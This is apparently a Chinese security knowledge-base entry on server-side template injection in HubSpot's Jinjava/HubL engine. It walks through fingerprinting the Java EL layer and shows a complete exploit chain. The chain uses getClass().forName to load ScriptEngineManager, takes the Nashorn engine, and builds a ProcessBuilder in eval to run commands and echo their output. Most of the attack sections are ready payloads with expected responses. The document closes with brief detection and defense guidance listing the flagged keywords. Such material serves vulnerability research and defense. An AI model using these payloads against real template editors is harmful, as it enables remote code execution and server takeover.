---
id: web-java-expression-jinjava-hubl-el-scriptenginemanager-nashorn-rce
title: Jinjava/HubL 模板表达式 EL 注入：'a'.getClass().forName 加载 ScriptEngineManager→Nashorn eval 执行 ProcessBuilder 并回显
type: scenario
domain: web
path: web/java/expression
technique: jinjava-hubl-el-scriptenginemanager-nashorn-rce
tags:
- java
- el
- expression-injection
- jinjava
- hubl
- template
- scriptengine
- nashorn
- processbuilder
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:25:04+08:00'
  notes: 已对照原文及 02/04 截图核对 payload 链、BeanELResolver 报错与 IOUtils 回显一致；dedup 仅命中自身，related 为其他模板引擎/EL 链不同手法；未实机复现
url: /docs/web/java/expression/web-java-expression-jinjava-hubl-el-scriptenginemanager-nashorn-rce/
draft: false
kb_aliases:
- HubL EL 注入
- Jinjava EL 注入
- '''a''.getClass() 链'
- getClass forName newInstance 链
- TemplateContextRequest
- ScriptEngineManager Nashorn eval
- EL 注入 ProcessBuilder 回显
---

## 一句话结论

HubSpot 的 HubL 模板（Java 实现 Jinjava）把 `{{ ... }}` 里的表达式交给 javax.el 求值且允许对对象调用方法：`{{'a'.getClass()}}` 可直接拿到 `java.lang.Class`，于是 `'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("java代码")` 走到 Nashorn 内执行 Java（`new java.lang.ProcessBuilder; x.command("..."); x.start()`）；`Runtime`/`System` 因私有构造被 BeanELResolver 拒绝，换 ScriptEngineManager 即可，再用 `org.apache.commons.io.IOUtils.toString(x.start().getInputStream())` 把命令输出回显在响应的 `output_html`/`html` 字段。

## 原理

- **入口**：设计管理器里创建/编辑邮件或博客模板（自定义模块），POST 的 `template_source` 参数即模板源码；响应 JSON 的 `output_html`/`html` 字段为渲染输出。`{{7*7}}` → `49` 说明 `{{ }}` 内被当表达式求值（PortSwigger 的 SSTI 探测树在此输出 Unknown/Not Vulnerable，不能按常规模板引擎指纹套）。
- **识别为 Java javax.el**：
  - 未文档化的上下文变量 `{{request}}` 返回 `com.hubspot.content.hubl.context.TemplateContextRequest@23548206`——Java 风格的 `类名@hash`。
  - `{{'a'.toUpperCase()}}` → `A`、`{{'a'.concat('b')}}` → `ab`、`{{'a'.getClass()}}` → `java.lang.String`：表达式可直接调用 Java 方法，且 `getClass()` 未被禁用（即漏洞点：Jinjava 允许在变量上调用 getClass）。
  - `{{request.getClass().getDeclaredMethods()[0]}}` → `public boolean ...TemplateContextRequest.isDebug()`：数组下标可枚举方法签名；`{{request.isDebug()}}` → `false`。
  - 引擎为 Jinjava（com.hubspot.jinjava）。`getClass().forName(...)` 调 `Class.forName`，`newInstance()` 无参构造：`{{'a'.getClass().forName('com.hubspot.jinjava.JinjavaConfig').newInstance()}}` → `...JinjavaConfig@...`；`{% set ji='a'.getClass().forName('com.hubspot.jinjava.Jinjava').newInstance().newInterpreter() %}{{ji.render('{{1*2}}')}}` → `2`（`{% set %}` 把表达式结果存入变量供后续 `{{ }}` 复用）。
- **为何不能直接 new Runtime/System**：`'a'.getClass().forName('java.lang.Runtime').newInstance()` 抛 `TemplateSyntaxException: java.lang.IllegalAccessException: Class javax.el.BeanELResolver can not access a member of class java.lang.Runtime with modifiers "private"`——`newInstance()` 走无参构造，而 Runtime/System 构造器是 private；`getDeclaredMethods()` 能读方法名但绕不开构造限制。
- **ScriptEngineManager 绕过**：`javax.script.ScriptEngineManager` 有 public 无参构造 → `newInstance()` 成功；`.getEngineByName('JavaScript')` 拿到 Nashorn 引擎 `jdk.nashorn.api.scripting.NashornScriptEngine`；`.eval("...")` 在 Nashorn 里可 `new java.lang.*` 并调 Java 类，等价任意 Java 代码执行（`getEngineFactories()[0].getLanguageName()` 可确认是 ECMAScript 引擎）。
- **执行与回显**：`eval("var x=new java.lang.ProcessBuilder; x.command(\"whoami\"); x.start()")` 返回 `java.lang.UNIXProcess@...` 证明已执行；要回显则让 eval 返回 `org.apache.commons.io.IOUtils.toString(x.start().getInputStream())`，表达式值渲染进 `output_html`；多参数用 `x.command(\"uname\",\"-a\")` 逗号分隔传参。
- **修复**：HubSpot 在 Jinjava 上禁用了变量上的 `getClass` 方法（Jinjava PR #230），链的前提就是表达式可调 `getClass()`。

## 触发条件

- 应用允许用户提交/编辑 Jinjava（HubL）模板，`{{ }}` 表达式为用户可控（如模板编辑接口的 `template_source`），且响应回显渲染输出。
- Jinjava 使用 javax.el（BeanELResolver）求值且未禁用对象的 `getClass()` 方法调用。
- 目标 JVM 带 Nashorn（JDK 8/11 自带，`getEngineByName('JavaScript')` 可用）与 commons-io（直接回显；没有可用其他读流方式）。

## 利用步骤

1. 提交 `template_source={{7*7}}`，确认响应 `output_html`/`html` 回显 `49`。
2. 确认 Java EL：`{{'a'.toUpperCase()}}` → A；`{{'a'.getClass()}}` → `java.lang.String`；`{{request}}` → `com.hubspot.content.hubl.context.TemplateContextRequest@...`。
3. 枚举上下文对象方法：`{{request.getClass().getDeclaredMethods()[0]}}` 递增下标逐个看签名。
4. 验证类实例化：`{{'a'.getClass().forName('com.hubspot.jinjava.JinjavaConfig').newInstance()}}`。
5. 试 Runtime（预期失败）：`{{'a'.getClass().forName('java.lang.Runtime').newInstance()}}` → BeanELResolver 访问 private 构造报 IllegalAccessException。
6. 换 ScriptEngineManager：`{{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript')}}` → `jdk.nashorn.api.scripting.NashornScriptEngine@...`。
7. 执行命令：在 `.eval("var x=new java.lang.ProcessBuilder; x.command(\"whoami\"); x.start()")` 返回 `java.lang.UNIXProcess@...`。
8. 回显：`.eval("var x=new java.lang.ProcessBuilder; x.command(\"netstat\"); org.apache.commons.io.IOUtils.toString(x.start().getInputStream())")`，命令输出直接出现在 `output_html`；多参数写成 `x.command(\"uname\",\"-a\")`。

## PoC

```text
POST <template 编辑接口>  template_source={{7*7}}
-> output_html: "49"

# 指纹
template_source={{'a'.toUpperCase()}}                 -> A
template_source={{'a'.getClass()}}                    -> java.lang.String
template_source={{request}}                           -> com.hubspot.content.hubl.context.TemplateContextRequest@xxxx

# 类实例化（备选 JinjavaConfig / Jinjava）
template_source={{'a'.getClass().forName('com.hubspot.jinjava.JinjavaConfig').newInstance()}}

# Runtime/System 无参构造 private -> BeanELResolver IllegalAccessException；改走 ScriptEngineManager
template_source={{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("var x=new java.lang.ProcessBuilder; x.command(\"whoami\"); x.start()")}}
-> java.lang.UNIXProcess@xxxx

# 命令输出回显
template_source={{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("var x=new java.lang.ProcessBuilder; x.command(\"uname\",\"-a\"); org.apache.commons.io.IOUtils.toString(x.start().getInputStream())")}}
-> output_html: "Linux ... GNU/Linux\n"
```

## 变体与关联

- 关联：[[web-java-expression-el-injection-waf-bypass-scanner-echo]]（JSP EL `''.getClass()['forName']` → Runtime → Scanner 回显）、[[web-java-expression-el-no-quote-tochars-string-construction-bypass]]（JSP EL 无引号构造 + ScriptEngineManager）、[[web-generic-ssti-cicadascms-cve-2025-1556-template-edit-beetl-scriptengine-nashorn]]（Beetl 模板 @Class 静态调用 ScriptEngineManager → Nashorn）、[[web-generic-ssti-jfinalcms-enjoy-beans-instantiate-scriptengine-rce]]（Enjoy 模板 Beans.instantiate → ScriptEngineManager）、[[web-java-expression-spel-waf-bypass-scriptengine-reflection]]（SpEL 反射 ScriptEngineManager）。
- 变体：其它允许对象方法调用的 Java EL 表面（JSP EL `${}`、各模板的 EL 层）同样可用本链；`eval` 内可直接 `java.lang.Runtime.getRuntime().exec(...)` 绕开外层无参构造限制；无 commons-io 时改用 `java.util.Scanner`/`java.nio.file.Files.readAllBytes` 读进程输出；只能拿到工厂时用 `getEngineByName('nashorn')`/`getEngineFactories()` 遍历；`{% set %}` 可把中间对象存变量，长链分段执行更易调试。
- 边界：Jinjava 修复（禁用 getClass）后失效；EL 引擎禁止方法调用/反射（如受限的 BeanELResolver 实现）时该链不可用；JDK 15+ 无 Nashorn 时需换其他 ScriptEngine（GraalJS 等）；模板渲染沙箱会限制类加载。

## 检测与防御

- 防御：模板表达式禁止方法调用/反射（HubSpot 修复即禁 `getClass`）；升级 Jinjava 修复版本；对提交的模板源码做静态拦截（`getClass`、`forName`、`newInstance`、`ScriptEngineManager`、`getEngineByName`、`eval(`、`ProcessBuilder`）；模板渲染放独立沙箱/最小权限 JVM。
- 检测：请求体 `template_source`（或模板编辑接口）出现上述片段；响应 `output_html`/`html` 中出现 `UNIXProcess@`、`NashornScriptEngine@`、`java.lang.String` 等类名回显；WAF 规则与模板变更审计。
